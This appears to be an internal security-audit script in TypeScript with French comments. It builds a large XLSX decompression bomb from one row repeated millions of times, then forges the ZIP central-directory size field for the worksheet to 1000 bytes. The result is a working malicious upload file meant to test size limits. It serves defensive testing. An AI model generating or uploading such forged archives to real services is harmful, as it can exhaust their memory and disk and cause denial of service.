/**
 * U7 (#18, suite) : ZIP à taille déclarée falsifiée, à grande échelle. Une seule ligne de feuille répétée N fois (compresse ~1000:1).
 *   npx tsx scripts/audit/u7-zip-big.mts build <dir> <MoDécompressés>
 *   (puis) npx tsx scripts/audit/u7-zip-lie.mts probe <dir>/forged.xlsx
 */
import { mkdirSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';

const [, dir, mbArg] = process.argv.slice(2);
const { default: JSZip } = await import('jszip');
const ExcelJS = (await import('exceljs')).default;
const base = new ExcelJS.Workbook();
base.addWorksheet('Feuille1').addRow(['Nom', 'Prénom']);
const zip = await JSZip.loadAsync(Buffer.from(await base.xlsx.writeBuffer()));
const head = Buffer.from('<?xml version="1.0" encoding="UTF-8" standalone="yes"?><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData>');
const row = Buffer.from('<row r="1"><c r="A1" t="inlineStr"><is><t>x</t></is></c></row>');
const tail = Buffer.from('</sheetData></worksheet>');
const target = Number(mbArg) * 1048576;
const count = Math.floor(target / row.length);
const body = Buffer.alloc(head.length + count * row.length + tail.length);
head.copy(body, 0);
for (let i = 0; i < count; i += 1) row.copy(body, head.length + i * row.length);
tail.copy(body, head.length + count * row.length);
zip.file('xl/worksheets/sheet1.xml', body);
const honest = Buffer.from(await zip.generateAsync({ type: 'nodebuffer', compression: 'DEFLATE', compressionOptions: { level: 9 } }));
const forged = Buffer.from(honest);
let eocd = forged.length - 22;
while (eocd >= 0 && forged.readUInt32LE(eocd) !== 0x06054b50) eocd -= 1;
const entries = forged.readUInt16LE(eocd + 10);
let offset = forged.readUInt32LE(eocd + 16);
for (let i = 0; i < entries; i += 1) {
  const n = forged.readUInt16LE(offset + 28);
  if (forged.toString('utf8', offset + 46, offset + 46 + n) === 'xl/worksheets/sheet1.xml') forged.writeUInt32LE(1000, offset + 24);
  offset += 46 + n + forged.readUInt16LE(offset + 30) + forged.readUInt16LE(offset + 32);
}
mkdirSync(dir!, { recursive: true });
writeFileSync(join(dir!, 'forged.xlsx'), forged);
console.log(JSON.stringify({ decompressedMB: Math.round(body.length / 1048576), uploadKB: Math.round(forged.length / 1024) }));
